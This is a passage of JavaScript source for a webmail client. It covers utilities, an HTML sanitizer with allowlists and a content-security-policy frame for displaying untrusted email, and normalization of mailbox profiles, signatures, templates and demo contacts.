/* js build 2026-12-21-1 */
(function () {
  'use strict';

  var TOOL_BUILD = '2026-12-21-1';
  console.log('[TOOL:BOOT] build ' + TOOL_BUILD + ' WebmailClient starting');

  /* ── Constants ───────────────────────────────────────────── */
  var WORKSPACE_SCHEMA_VERSION = 1;
  var WORKSPACE_WARN_BYTES = 800 * 1024;
  var WORKSPACE_HARD_LIMIT_BYTES = 1024 * 1024;
  var WORKSPACE_MAX_CONTACTS = 500;
  var WORKSPACE_MAX_DRAFTS = 50;
  var WORKSPACE_MAX_DRAFT_BYTES = 100 * 1024;
  var WORKSPACE_MAX_SIGNATURES = 10;
  var WORKSPACE_MAX_SIGNATURE_BYTES = 20 * 1024;
  var WORKSPACE_MAX_TEMPLATES = 30;
  var WORKSPACE_MAX_TEMPLATE_BYTES = 20 * 1024;
  var WORKSPACE_MAX_PROFILES = 10;
  var MAX_ATTACHMENT_BYTES = 5 * 1024 * 1024;
  var EMAIL_ADDRESS_PATTERN = /^[^\s@<>"]+@[^\s@<>"]+\.[^\s@<>"]{2,}$/;
  var DEFAULT_PAGE_SIZE = 50;
  var DEFAULT_COMPOSE_AUTOSAVE_DELAY_MS = 900;
  var DEFAULT_REFRESH_THROTTLE_MS = 60000;

  var PROVIDER_CAPABILITY_KEYS = [
    'listConnections', 'verifyConnection', 'getMailboxInfo',
    'listFolders', 'listMessages', 'getMessage', 'getAttachment',
    'setFlags', 'moveMessages', 'deleteMessages', 'searchMessages',
    'sendMessage', 'saveDraft', 'deleteDraft',
    'provisionDomains', 'provisionMailboxes',
    'provisionAliases', 'provisionForwarding', 'provisionAutoresponder',
    'provisionQuota', 'provisionAppPasswords', 'provisionTokens',
    'provisionSieve', 'provisionStats'
  ];

  var PROVIDER_OPERATION_LIST = [
    'listConnections', 'verifyConnection', 'getMailboxInfo',
    'listFolders', 'listMessages', 'getMessage', 'getAttachment',
    'setFlags', 'moveMessages', 'deleteMessages', 'searchMessages',
    'sendMessage', 'saveDraft', 'deleteDraft',
    'provisionDomains', 'provisionMailboxes',
    'provisionAliases', 'provisionForwarding', 'provisionAutoresponder',
    'provisionQuota', 'provisionAppPasswords', 'provisionTokens',
    'provisionSieve', 'provisionStats'
  ];

  var PROVIDER_ERROR_MESSAGES = {
    not_configured: 'No connection is configured for this provider yet.',
    not_connected: 'The connection is disconnected. Reconnect it in Settings, External Connections.',
    reauthorization_required: 'The connection must be reauthorized in Settings, External Connections.',
    forbidden_scope: 'The connection scope does not cover this operation.',
    forbidden_path: 'The request path is outside the connector allowlist.',
    blocked_host: 'The requested host is not allowed.',
    not_found: 'The item was not found in the mailbox.',
    rate_limited: 'The provider asked to slow down. Try again shortly.',
    too_large: 'The item is larger than the allowed limit.',
    timeout: 'The provider did not answer in time. Try again.',
    unsupported: 'This operation is not supported by the current connection.',
    invalid_input: 'The request contains invalid input.',
    unauthorized: 'Your session is not authorized. Sign in again.',
    internal_error: 'An internal error occurred. Try again.',
    capability_unsupported: 'This action needs a capability that is not available yet.',
    mail_auth_failed: 'The mailbox refused the sign-in. If an App Password exists, the main mailbox password no longer works for IMAP/SMTP - use the App Password or remove the App Password tag.',
    mail_tls_failed: 'A secure TLS connection to the mail server could not be established.',
    mailbox_not_found: 'The mailbox was not found on the mail server.',
    quota_exceeded: 'The mailbox quota is exceeded.',
    send_rejected: 'The mail server rejected the message.'
  };

  var CAPABILITY_REASON_MESSAGES = {
    'no-api-method': 'the provider API has no method for this action',
    'needs-imap-bridge': 'needs the IMAP/SMTP bridge connection',
    'needs-smtp-bridge': 'needs the SMTP bridge connection',
    'connector-not-configured': 'the CMS connector is not configured',
    'platform-no-push': 'the platform has no push channel'
  };

  /* ── Small utilities ─────────────────────────────────────── */
  function byId(elementId) {
    return document.getElementById(elementId);
  }

  function nowIsoString() {
    return new Date().toISOString();
  }

  function cloneJson(value) {
    return JSON.parse(JSON.stringify(value));
  }

  function isPlainObject(value) {
    return !!value && typeof value === 'object' && !Array.isArray(value);
  }

  function asTrimmedString(value) {
    return typeof value === 'string' ? value.trim() : '';
  }

  function asString(value) {
    return typeof value === 'string' ? value : '';
  }

  function asNonNegativeNumber(value, fallbackValue) {
    var numericValue = typeof value === 'number' ? value : parseFloat(value);
    if (!isFinite(numericValue) || numericValue < 0) return fallbackValue;
    return numericValue;
  }

  function escapeHtmlText(value) {
    return String(value == null ? '' : value)
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;')
      .replace(/'/g, '&#39;');
  }

  function formatBytes(byteCount) {
    var bytes = asNonNegativeNumber(byteCount, 0);
    if (bytes < 1024) return Math.round(bytes) + ' B';
    if (bytes < 1024 * 1024) return (bytes / 1024).toFixed(1) + ' KB';
    if (bytes < 1024 * 1024 * 1024) return (bytes / (1024 * 1024)).toFixed(1) + ' MB';
    return (bytes / (1024 * 1024 * 1024)).toFixed(2) + ' GB';
  }

  function parseIsoDateSafe(isoValue) {
    var date = isoValue ? new Date(isoValue) : new Date();
    if (isNaN(date.getTime())) return null;
    return date;
  }

  function isSameCalendarDay(firstDate, secondDate) {
    return firstDate.getFullYear() === secondDate.getFullYear() &&
      firstDate.getMonth() === secondDate.getMonth() &&
      firstDate.getDate() === secondDate.getDate();
  }

  function formatListDate(isoValue) {
    var date = parseIsoDateSafe(isoValue);
    if (!date) return '';
    var now = new Date();
    if (isSameCalendarDay(date, now)) {
      return String(date.getHours()).padStart(2, '0') + ':' + String(date.getMinutes()).padStart(2, '0');
    }
    var options = { month: 'short', day: 'numeric' };
    if (date.getFullYear() !== now.getFullYear()) options.year = 'numeric';
    try { return date.toLocaleDateString(undefined, options); } catch (error) { return date.toDateString(); }
  }

  function formatFullDate(isoValue) {
    var date = parseIsoDateSafe(isoValue);
    if (!date) return '';
    try {
      return date.toLocaleString(undefined, {
        year: 'numeric', month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit'
      });
    } catch (error) { return date.toISOString(); }
  }

  function formatClockTime(isoValue) {
    var date = parseIsoDateSafe(isoValue);
    if (!date) return '';
    return String(date.getHours()).padStart(2, '0') + ':' + String(date.getMinutes()).padStart(2, '0');
  }

  function generateId(prefixText) {
    return prefixText + '-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 8);
  }

  function buildInitials(displayNameOrEmail) {
    var text = asTrimmedString(displayNameOrEmail);
    if (!text) return '?';
    var emailSplitIndex = text.indexOf('@');
    var localPart = emailSplitIndex > 0 ? text.slice(0, emailSplitIndex) : text;
    var words = localPart.split(/[\s._-]+/).filter(function (word) { return word.length > 0; });
    if (words.length === 0) return '?';
    if (words.length === 1) return words[0].slice(0, 2).toUpperCase();
    return (words[0].charAt(0) + words[words.length - 1].charAt(0)).toUpperCase();
  }

  var AVATAR_COLOR_PALETTE = ['#2563eb', '#7c3aed', '#db2777', '#dc2626', '#ea580c', '#ca8a04', '#16a34a', '#0d9488', '#0284c7', '#4f46e5'];
  function avatarColorFor(seedText) {
    var text = asString(seedText) || '?';
    var hashValue = 0;
    for (var index = 0; index < text.length; index += 1) {
      hashValue = ((hashValue * 31) + text.charCodeAt(index)) >>> 0;
    }
    return AVATAR_COLOR_PALETTE[hashValue % AVATAR_COLOR_PALETTE.length];
  }

  function parseRecipientInput(rawInputText) {
    var text = asString(rawInputText);
    var tokens = text.split(/[,;]+/).map(function (token) { return token.trim(); }).filter(function (token) { return token.length > 0; });
    var validRecipients = [];
    var invalidTokens = [];
    tokens.forEach(function (token) {
      var email = token;
      var name = '';
      var angleMatch = /^(.*?)\s*<([^<>]+)>\s*$/.exec(token);
      if (angleMatch) {
        name = angleMatch[1].trim().replace(/^"|"$/g, '');
        email = angleMatch[2].trim();
      }
      if (!EMAIL_ADDRESS_PATTERN.test(email)) {
        invalidTokens.push(token);
        return;
      }
      validRecipients.push({ name: name, email: email });
    });
    return { valid: validRecipients, invalid: invalidTokens, all: validRecipients };
  }

  function formatRecipientForInput(recipient) {
    if (!recipient || !recipient.email) return '';
    if (recipient.name && recipient.name !== recipient.email) {
      var safeName = /[,;<>"]/.test(recipient.name) ? '"' + recipient.name.replace(/"/g, '') + '"' : recipient.name;
      return safeName + ' <' + recipient.email + '>';
    }
    return recipient.email;
  }

  function formatRecipientListForInput(recipients) {
    return (Array.isArray(recipients) ? recipients : []).map(formatRecipientForInput).filter(Boolean).join(', ');
  }

  function normalizeRecipientList(recipients) {
    if (!Array.isArray(recipients)) return [];
    var seenEmails = {};
    var normalized = [];
    recipients.forEach(function (recipient) {
      if (!recipient || typeof recipient !== 'object') return;
      var email = asTrimmedString(recipient.email).toLowerCase();
      if (!EMAIL_ADDRESS_PATTERN.test(email)) return;
      if (seenEmails[email]) return;
      seenEmails[email] = true;
      normalized.push({ name: asTrimmedString(recipient.name), email: email });
    });
    return normalized;
  }

  function htmlToPlainText(rawHtml) {
    var htmlText = asString(rawHtml);
    if (!htmlText) return '';
    var withBreaks = htmlText
      .replace(/<br\s*\/?>/gi, '\n')
      .replace(/<\/(p|div|li|tr|h[1-6]|blockquote|table)>/gi, '\n')
      .replace(/<li[^>]*>/gi, '- ');
    var parsedDocument = new DOMParser().parseFromString(withBreaks, 'text/html');
    var textContent = parsedDocument.body ? (parsedDocument.body.textContent || '') : '';
    return textContent
      .replace(/\u00a0/g, ' ')
      .replace(/[ \t]+\n/g, '\n')
      .replace(/\n[ \t]+/g, '\n')
      .replace(/[ \t]{2,}/g, ' ')
      .replace(/\n{3,}/g, '\n\n')
      .trim();
  }

  function plainTextToSafeHtml(plainText) {
    return escapeHtmlText(asString(plainText)).replace(/\n/g, '<br>');
  }

  function snippetOf(textValue, maxLength) {
    var text = asString(textValue).replace(/\s+/g, ' ').trim();
    var limit = maxLength || 160;
    return text.length > limit ? text.slice(0, limit - 1) + '…' : text;
  }

  function normalizeErrorCode(errorValue) {
    if (!errorValue) return 'internal_error';
    if (typeof errorValue === 'string') return errorValue;
    if (typeof errorValue === 'object') {
      if (typeof errorValue.code === 'string') return errorValue.code;
      if (typeof errorValue.error === 'string') return errorValue.error;
      if (typeof errorValue.message === 'string') return errorValue.message;
    }
    return String(errorValue);
  }

  function describeProviderError(errorValue) {
    var errorCode = normalizeErrorCode(errorValue);
    if (PROVIDER_ERROR_MESSAGES[errorCode]) return PROVIDER_ERROR_MESSAGES[errorCode];
    var omaMatch = /^oma_error_(\d+)$/.exec(errorCode);
    if (omaMatch) return 'OpenSRS Mail API error ' + omaMatch[1] + ' - the request was refused by OpenSRS.';
    return 'The operation failed (' + errorCode + ').';
  }

  /* ── WmcSanitizer - untrusted email HTML pipeline ────────── */
  var WMC_ALLOWED_EMAIL_TAGS = {
    a: true, abbr: true, b: true, blockquote: true, br: true, caption: true, center: true,
    cite: true, code: true, col: true, colgroup: true, dd: true, del: true, div: true,
    dl: true, dt: true, em: true, figcaption: true, figure: true, font: true,
    h1: true, h2: true, h3: true, h4: true, h5: true, h6: true, hr: true, i: true,
    img: true, ins: true, li: true, mark: true, ol: true, p: true, pre: true, q: true,
    s: true, small: true, span: true, strike: true, strong: true, sub: true, sup: true,
    table: true, tbody: true, td: true, tfoot: true, th: true, thead: true, tr: true,
    u: true, ul: true
  };

  var WMC_VOID_EMAIL_TAGS = { br: true, col: true, hr: true, img: true };

  var WMC_DROPPED_EMAIL_TAGS = {
    script: true, style: true, iframe: true, frame: true, frameset: true, object: true,
    embed: true, applet: true, form: true, input: true, button: true, select: true,
    option: true, optgroup: true, textarea: true, label: true, fieldset: true,
    legend: true, meta: true, link: true, base: true, title: true, head: true,
    svg: true, math: true, canvas: true, template: true, noscript: true,
    audio: true, video: true, source: true, track: true, portal: true
  };

  var WMC_ALLOWED_EMAIL_ATTRIBUTES = {
    href: true, src: true, alt: true, title: true, width: true, height: true,
    colspan: true, rowspan: true, style: true, align: true, valign: true, dir: true,
    lang: true, cellpadding: true, cellspacing: true, border: true, bgcolor: true
  };

  var WMC_ALLOWED_STYLE_PROPERTIES = {
    'background-color': true, 'border': true, 'border-bottom': true, 'border-collapse': true,
    'border-color': true, 'border-left': true, 'border-radius': true, 'border-right': true,
    'border-spacing': true, 'border-style': true, 'border-top': true, 'border-width': true,
    'color': true, 'display': true, 'float': true, 'font-family': true, 'font-size': true,
    'font-style': true, 'font-weight': true, 'height': true, 'letter-spacing': true,
    'line-height': true, 'list-style-type': true, 'margin': true, 'margin-bottom': true,
    'margin-left': true, 'margin-right': true, 'margin-top': true, 'max-height': true,
    'max-width': true, 'min-height': true, 'min-width': true, 'overflow-wrap': true,
    'padding': true, 'padding-bottom': true, 'padding-left': true, 'padding-right': true,
    'padding-top': true, 'table-layout': true, 'text-align': true, 'text-decoration': true,
    'text-indent': true, 'text-transform': true, 'vertical-align': true, 'white-space': true,
    'width': true, 'word-break': true
  };

  function normalizeUrlCandidate(rawValue) {
    if (typeof rawValue !== 'string') return '';
    return rawValue.trim().replace(/[\u0000-\u0020\u007f]+/g, '');
  }

  function isSafeLinkUrl(rawUrl) {
    var cleanedUrl = normalizeUrlCandidate(rawUrl);
    if (!cleanedUrl) return false;
    if (/^https?:\/\/[^\s]+$/i.test(cleanedUrl)) return true;
    if (/^mailto:[^\s]+$/i.test(cleanedUrl)) return true;
    if (/^tel:[0-9+().-]+$/i.test(cleanedUrl)) return true;
    return false;
  }

  function classifyEmailImageSource(rawSrc, allowRemoteImages) {
    var candidate = normalizeUrlCandidate(rawSrc);
    if (!candidate) return { allowed: false, remote: false, cid: false };
    if (/^data:image\/(png|jpe?g|gif|webp);base64,[a-z0-9+/=]+$/i.test(candidate)) {
      return { allowed: true, remote: false, cid: false };
    }
    if (/^cid:/i.test(candidate)) return { allowed: false, remote: false, cid: true };
    if (/^https:\/\//i.test(candidate)) return { allowed: !!allowRemoteImages, remote: true, cid: false };
    if (/^http:\/\//i.test(candidate)) return { allowed: false, remote: true, cid: false };
    return { allowed: false, remote: false, cid: false };
  }

  function sanitizeInlineStyle(styleText) {
    if (typeof styleText !== 'string' || !styleText.trim()) return '';
    var keptDeclarations = [];
    styleText.split(';').forEach(function (declaration) {
      var separatorIndex = declaration.indexOf(':');
      if (separatorIndex === -1) return;
      var propertyName = declaration.slice(0, separatorIndex).trim().toLowerCase();
      var propertyValue = declaration.slice(separatorIndex + 1).trim();
      if (!WMC_ALLOWED_STYLE_PROPERTIES[propertyName] || !propertyValue) return;
      if (propertyValue.length > 400) return;
      var loweredValue = propertyValue.toLowerCase();
      if (loweredValue.indexOf('url(') !== -1) return;
      if (loweredValue.indexOf('expression') !== -1) return;
      if (loweredValue.indexOf('@import') !== -1) return;
      if (loweredValue.indexOf('javascript:') !== -1) return;
      if (loweredValue.indexOf('vbscript:') !== -1) return;
      if (loweredValue.indexOf('behavior') !== -1) return;
      if (loweredValue.indexOf('-moz-binding') !== -1) return;
      if (loweredValue.indexOf('\\') !== -1) return;
      if (loweredValue.indexOf('fixed') !== -1) return;
      if (loweredValue.indexOf('sticky') !== -1) return;
      keptDeclarations.push(propertyName + ': ' + propertyValue);
    });
    return keptDeclarations.join('; ');
  }

  function sanitizeEmailHtml(rawHtml, options) {
    var sanitizeOptions = options || {};
    var allowRemoteImages = !!sanitizeOptions.allowRemoteImages;
    var inlineImageMap = isPlainObject(sanitizeOptions.inlineImageMap) ? sanitizeOptions.inlineImageMap : {};
    var counters = { strippedElements: 0, strippedAttributes: 0, blockedRemoteImages: 0, rewrittenInlineImages: 0 };
    var outputParts = [];
    var remoteImageReferenceCount = 0;

    var parsedDocument = new DOMParser().parseFromString(asString(rawHtml), 'text/html');
    var sourceRoot = parsedDocument.body || parsedDocument.documentElement;

    function serializeChildren(parentNode) {
      var childNodes = parentNode.childNodes;
      for (var childIndex = 0; childIndex < childNodes.length; childIndex += 1) {
        var childNode = childNodes[childIndex];
        if (childNode.nodeType === 3) {
          outputParts.push(escapeHtmlText(childNode.nodeValue || ''));
        } else if (childNode.nodeType === 1) {
          serializeElement(childNode);
        }
      }
    }

    function serializeElement(element) {
      var tagName = element.tagName.toLowerCase();
      if (WMC_DROPPED_EMAIL_TAGS[tagName]) {
        counters.strippedElements += 1;
        return;
      }
      if (!WMC_ALLOWED_EMAIL_TAGS[tagName]) {
        serializeChildren(element);
        return;
      }

      if (tagName === 'img') {
        var precheckSource = classifyEmailImageSource(element.getAttribute('src') || '', allowRemoteImages);
        if (precheckSource.remote && !precheckSource.allowed) {
          counters.blockedRemoteImages += 1;
          remoteImageReferenceCount += 1;
          var blockedAltText = asTrimmedString(element.getAttribute('alt')) || 'Remote image';
          outputParts.push('<span data-wmc-blocked-image="1">Remote image blocked: ' + escapeHtmlText(blockedAltText) + '</span>');
          return;
        }
      }

      var outputAttributes = [];
      var elementAttributes = element.attributes;
      for (var attributeIndex = 0; attributeIndex < elementAttributes.length; attributeIndex += 1) {
        var attribute = elementAttributes[attributeIndex];
        var attributeName = attribute.name.toLowerCase();
        var attributeValue = attribute.value || '';
        if (attributeName.indexOf('on') === 0) {
          counters.strippedAttributes += 1;
          continue;
        }
        if (!WMC_ALLOWED_EMAIL_ATTRIBUTES[attributeName]) {
          counters.strippedAttributes += 1;
          continue;
        }

        if (attributeName === 'href') {
          if (!isSafeLinkUrl(attributeValue)) {
            counters.strippedAttributes += 1;
            continue;
          }
          outputAttributes.push('href="' + escapeHtmlText(attributeValue.trim()) + '" rel="noopener noreferrer nofollow"');
          continue;
        }

        if (attributeName === 'src') {
          if (tagName !== 'img') {
            counters.strippedAttributes += 1;
            continue;
          }
          var sourceCandidate = attributeValue.trim();
          var cidMatch = /^cid:(.+)$/i.exec(sourceCandidate);
          if (cidMatch) {
            var contentId = cidMatch[1].trim().replace(/^<|>$/g, '');
            var inlineDataUrl = inlineImageMap[contentId] || inlineImageMap[sourceCandidate.slice(4).replace(/^<|>$/g, '')] || '';
            if (/^data:image\//i.test(inlineDataUrl)) {
              outputAttributes.push('src="' + escapeHtmlText(inlineDataUrl) + '"');
              counters.rewrittenInlineImages += 1;
            } else {
              counters.strippedAttributes += 1;
            }
            continue;
          }
          var sourceCheck = classifyEmailImageSource(sourceCandidate, allowRemoteImages);
          if (sourceCheck.remote) remoteImageReferenceCount += 1;
          if (sourceCheck.remote && !sourceCheck.allowed) {
            counters.blockedRemoteImages += 1;
            outputAttributes.push('data-wmc-blocked-image="1"');
            continue;
          }
          if (!sourceCheck.allowed) {
            counters.strippedAttributes += 1;
            continue;
          }
          outputAttributes.push('src="' + escapeHtmlText(sourceCandidate) + '"');
          continue;
        }

        if (attributeName === 'style') {
          var safeStyleText = sanitizeInlineStyle(attributeValue);
          if (safeStyleText) outputAttributes.push('style="' + escapeHtmlText(safeStyleText) + '"');
          continue;
        }

        var trimmedValue = attributeValue.trim();
        if (attributeName === 'width' || attributeName === 'height' || attributeName === 'colspan' ||
            attributeName === 'rowspan' || attributeName === 'cellpadding' || attributeName === 'cellspacing' ||
            attributeName === 'border') {
          if (!/^[0-9%]{1,5}(px)?$/i.test(trimmedValue)) {
            counters.strippedAttributes += 1;
            continue;
          }
        } else if (attributeName === 'align') {
          if (!/^(left|center|right|justify)$/i.test(trimmedValue)) continue;
        } else if (attributeName === 'valign') {
          if (!/^(top|middle|bottom|baseline)$/i.test(trimmedValue)) continue;
        } else if (attributeName === 'dir') {
          if (!/^(ltr|rtl|auto)$/i.test(trimmedValue)) continue;
        } else if (attributeName === 'bgcolor') {
          if (!/^(#[0-9a-f]{3,8}|[a-z]{3,20})$/i.test(trimmedValue)) continue;
        }
        outputAttributes.push(attributeName + '="' + escapeHtmlText(trimmedValue) + '"');
      }

      outputParts.push('<' + tagName + (outputAttributes.length ? ' ' + outputAttributes.join(' ') : '') + '>');
      if (WMC_VOID_EMAIL_TAGS[tagName]) return;
      serializeChildren(element);
      outputParts.push('</' + tagName + '>');
    }

    if (sourceRoot) serializeChildren(sourceRoot);

    var plainText = sourceRoot ? (sourceRoot.textContent || '') : '';
    plainText = plainText.replace(/\u00a0/g, ' ').replace(/[ \t]+/g, ' ').replace(/\n{3,}/g, '\n\n').trim();

    return {
      html: outputParts.join(''),
      counters: counters,
      hasRemoteImages: remoteImageReferenceCount > 0,
      text: plainText.slice(0, 10000)
    };
  }

  /* ── Email frame document ────────────────────────────────── */
  var EMAIL_FRAME_CSS = [
    "html,body{margin:0;padding:0;background:#ffffff;}",
    "body{padding:18px 20px;font-family:'Segoe UI',system-ui,-apple-system,sans-serif;font-size:15px;line-height:1.55;color:#1e293b;word-break:break-word;overflow-wrap:anywhere;}",
    "img{max-width:100%;height:auto;border:0;}",
    "a{color:#1d4ed8;text-decoration:underline;}",
    "p{margin:0 0 12px;}",
    "h1,h2,h3,h4{line-height:1.3;margin:18px 0 10px;}",
    "h1{font-size:22px;}h2{font-size:19px;}h3{font-size:17px;}",
    "blockquote{margin:12px 0;padding:4px 14px;border-left:3px solid #cbd5e1;color:#475569;}",
    "table{border-collapse:collapse;max-width:100%;}",
    "td,th{padding:6px 8px;vertical-align:top;}",
    "pre{white-space:pre-wrap;background:#f1f5f9;padding:10px 12px;border-radius:8px;font-size:13.5px;}",
    "[data-wmc-blocked-image]{display:inline-block;border:1px dashed #94a3b8;border-radius:8px;background:#f1f5f9;padding:8px 12px;font-size:12px;color:#64748b;}",
    "@media (max-width:640px){body{padding:14px 12px;}}"
  ].join('');

  function buildEmailFrameDocument(sanitizedHtml, options) {
    var frameOptions = options || {};
    var imageSourcePolicy = frameOptions.allowRemoteImages ? 'img-src data: blob: https:;' : 'img-src data: blob:;';
    var contentSecurityPolicy = "default-src 'none'; " + imageSourcePolicy +
      " style-src 'unsafe-inline'; font-src 'none'; media-src 'none'; script-src 'none'; form-action 'none'; base-uri 'none'";
    return '<!DOCTYPE html><html><head><meta charset="utf-8">' +
      '<meta http-equiv="Content-Security-Policy" content="' + contentSecurityPolicy + '">' +
      '<meta name="referrer" content="no-referrer">' +
      '<style>' + EMAIL_FRAME_CSS + '</style></head><body>' + asString(sanitizedHtml) + '</body></html>';
  }

  /* ── Application state ──────────────────────────────────── */
  var workspaceState = null;
  var lastStagedWorkspaceJson = '';
  var lastPersistedWorkspaceJson = '';
  var persistTimerHandle = 0;
  var budgetWarningThresholdReached = 0;

  var currentUser = null;
  var isReadOnlyMode = false;
  var permissions = { canEdit: true, isAdmin: false };
  var toolIdentityUnavailable = false;

  var connectorState = { available: false, loaded: false, connections: [], errorCode: '' };
  var activeMailboxProfileId = '';
  var folderList = [];
  var activeFolderPath = '';
  var activeFolderRole = '';
  var messageHeaders = [];
  var listCursor = '';
  var listHasMore = false;
  var listLoading = false;
  var searchQuery = '';
  var bulkSelectedUids = {};
  var selectedMessageUid = '';
  var selectedMessage = null;
  var readerAllowRemoteImages = false;
  var readerLoading = false;
  var listLastRefreshedAt = 0;
  var composeState = null;
  var composeAutosaveTimerHandle = 0;
  var modalState = null;
  var contactsModalState = { view: 'list', editingContactId: '', searchQuery: '' };
  var settingsModalState = { view: 'main', editingSignatureId: '', editingTemplateId: '' };
  var autoRefreshTimerHandle = 0;
  var isBooted = false;

  /* ── Default workspace and normalization ────────────────── */
  function createDefaultWorkspace() {
    var createdIso = nowIsoString();
    return {
      version: WORKSPACE_SCHEMA_VERSION,
      workspace: { title: 'Webmail workspace', timezone: 'UTC', theme: 'light' },
      mailboxProfiles: [{
        id: 'profile-demo',
        connectionId: 'mock-connection-1',
        provider: 'mock',
        accountName: 'alex@example.com',
        displayName: 'Demo Mailbox (mock data)',
        cluster: 'A',
        defaultIdentityId: 'identity-demo',
        createdAt: createdIso,
        lastVerifiedAt: ''
      }],
      identities: [{
        id: 'identity-demo',
        mailboxProfileId: 'profile-demo',
        fromName: 'Alex Carter',
        fromAddress: 'alex@example.com',
        replyTo: '',
        signatureId: 'signature-default'
      }],
      signatures: [{
        id: 'signature-default',
        name: 'Default signature',
        format: 'html',
        content: '<p><strong>Alex Carter</strong><br>Account Manager<br>Example Hosting Co.</p>',
        isDefault: true
      }],
      templates: [
        {
          id: 'template-followup',
          name: 'Follow-up',
          subject: 'Following up on our conversation',
          bodyHtml: '<p>Hello,</p><p>Thank you for your time. I wanted to follow up on our conversation and share the next steps.</p><p>Best regards,</p>'
        },
        {
          id: 'template-out-of-office',
          name: 'Out of office',
          subject: 'Out of office',
          bodyHtml: '<p>Hello,</p><p>I am currently out of the office and will reply when I return. For urgent matters, please contact the team.</p><p>Thank you,</p>'
        }
      ],
      contacts: [
        {
          id: 'contact-jordan-lee',
          displayName: 'Jordan Lee',
          firstName: 'Jordan',
          lastName: 'Lee',
          emails: ['jordan.lee@example.com'],
          phone: '',
          company: 'Example Retail Group',
          jobTitle: 'Operations Lead',
          notes: '',
          updatedAt: createdIso
        },
        {
          id: 'contact-sam-rivera',
          displayName: 'Sam Rivera',
          firstName: 'Sam',
          lastName: 'Rivera',
          emails: ['sam.rivera@example.org'],
          phone: '',
          company: 'Example Studio',
          jobTitle: 'Marketing Manager',
          notes: '',
          updatedAt: createdIso
        },
        {
          id: 'contact-morgan-patel',
          displayName: 'Morgan Patel',
          firstName: 'Morgan',
          lastName: 'Patel',
          emails: ['morgan.patel@example.net'],
          phone: '',
          company: 'Example Logistics',
          jobTitle: 'IT Coordinator',
          notes: '',
          updatedAt: createdIso
        }
      ],
      drafts: [],
      syncState: {},
      preferences: {
        blockRemoteImages: true,
        pageSize: DEFAULT_PAGE_SIZE,
        autoRefreshSeconds: 0,
        signatureOnReply: true,
        confirmBeforeDelete: true
      },
      ui: {
        lastMailboxProfileId: 'profile-demo',
        lastFolderPath: '',
        density: 'comfortable'
      }
    };
  }

  function dedupeById(items) {
    var seenIds = {};
    return items.filter(function (item) {
      if (!item || !item.id || seenIds[item.id]) return false;
      seenIds[item.id] = true;
      return true;
    });
  }

  function normalizeMailboxProfiles(rawProfiles) {
    if (!Array.isArray(rawProfiles)) return [];
    var allowedClusters = { A: true, B: true, test: true };
    var normalizedProfiles = [];
    rawProfiles.forEach(function (rawProfile) {
      if (!isPlainObject(rawProfile)) return;
      var profileId = asTrimmedString(rawProfile.id);
      if (!profileId) return;
      var providerId = asTrimmedString(rawProfile.provider).toLowerCase() || 'mock';
      normalizedProfiles.push({
        id: profileId,
        connectionId: asTrimmedString(rawProfile.connectionId),
        provider: providerId,
        accountName: asTrimmedString(rawProfile.accountName).toLowerCase(),
        displayName: asTrimmedString(rawProfile.displayName) || asTrimmedString(rawProfile.accountName) || 'Mailbox',
        cluster: allowedClusters[rawProfile.cluster] ? rawProfile.cluster : 'A',
        defaultIdentityId: asTrimmedString(rawProfile.defaultIdentityId),
        createdAt: asTrimmedString(rawProfile.createdAt) || nowIsoString(),
        lastVerifiedAt: asTrimmedString(rawProfile.lastVerifiedAt)
      });
    });
    return dedupeById(normalizedProfiles).slice(0, WORKSPACE_MAX_PROFILES);
  }

  function normalizeIdentities(rawIdentities, profiles) {
    var knownProfileIds = {};
    profiles.forEach(function (profile) { knownProfileIds[profile.id] = true; });
    if (!Array.isArray(rawIdentities)) return [];
    var normalizedIdentities = [];
    rawIdentities.forEach(function (rawIdentity) {
      if (!isPlainObject(rawIdentity)) return;
      var identityId = asTrimmedString(rawIdentity.id);
      var profileId = asTrimmedString(rawIdentity.mailboxProfileId);
      if (!identityId || !knownProfileIds[profileId]) return;
      normalizedIdentities.push({
        id: identityId,
        mailboxProfileId: profileId,
        fromName: asTrimmedString(rawIdentity.fromName).slice(0, 120),
        fromAddress: asTrimmedString(rawIdentity.fromAddress).toLowerCase(),
        replyTo: asTrimmedString(rawIdentity.replyTo).toLowerCase(),
        signatureId: asTrimmedString(rawIdentity.signatureId)
      });
    });
    return dedupeById(normalizedIdentities);
  }

  function normalizeSignatures(rawSignatures) {
    if (!Array.isArray(rawSignatures)) return [];
    var normalizedSignatures = [];
    rawSignatures.forEach(function (rawSignature) {
      if (!isPlainObject(rawSignature)) return;
      var signatureId = asTrimmedString(rawSignature.id);
      if (!signatureId) return;
      normalizedSignatures.push({
        id: signatureId,
        name: asTrimmedString(rawSignature.name).slice(0, 80) || 'Signature',
        format: 'html',
        content: asString(rawSignature.content).slice(0, WORKSPACE_MAX_SIGNATURE_BYTES),
        isDefault: !!rawSignature.isDefault
      });
    });
    var dedupedSignatures = dedupeById(normalizedSignatures).slice(0, WORKSPACE_MAX_SIGNATURES);
    var defaultFound = false;
    dedupedSignatures.forEach(function (signature) {
      if (signature.isDefault && !defaultFound) {
        defaultFound = true;
      } else if (signature.isDefault && defaultFound) {
        signature.isDefault = false;
      }
    });
    return dedupedSignatures;
  }

  function normalizeTemplates(rawTemplates) {
    if (!Array.isArray(rawTemplates)) return [];
    var normalizedTemplates = [];
    rawTemplates.forEach(function (rawTemplate) {
      if (!isPlainObject(rawTemplate)) return;
      var templateId = asTrimmedString(rawTemplate.id);
      if (!templateId) return;
      normalizedTemplates.push({
        id: templateId,
        name: asTrimmedString(rawTemplate.name).slice(0, 80) || 'Template',
        subject: asTrimmedString(rawTemplate.subject).slice(0, 250),
        bodyHtml: asString(rawTemplate.bodyHtml).slice(0, WORKSPACE_MAX_TEMPLATE_BYTES)
      });
    });
    return dedupeById(normalizedTemplates).slice(0, WORKSPACE_MAX_TEMPLATES);
  }

  function normalizeContactEmails(rawEmails) {
    if (!Array.isArray(rawEmails)) return [];
    var seenEmails = {};
    var normalizedEmails = [];
    rawEmails.forEach(function (rawEmail) {
      if (typeof rawEmail !== 'string') return;
      var email = rawEmail.trim().toLowerCase();
      if (!EMAIL_ADDRESS_PATTERN.test(email) || seenEmails[email]) return;
      seenEmails[email] = true;
      normalizedEmails.push(email);
    });
    return normalizedEmails.slice(0, 5);
  }

  function normalizeContacts(rawContacts) {
    if (!Array.isArray(rawContacts)) return [];
    var normalizedContacts = [];
    rawContacts.forEach(function (rawContact) {
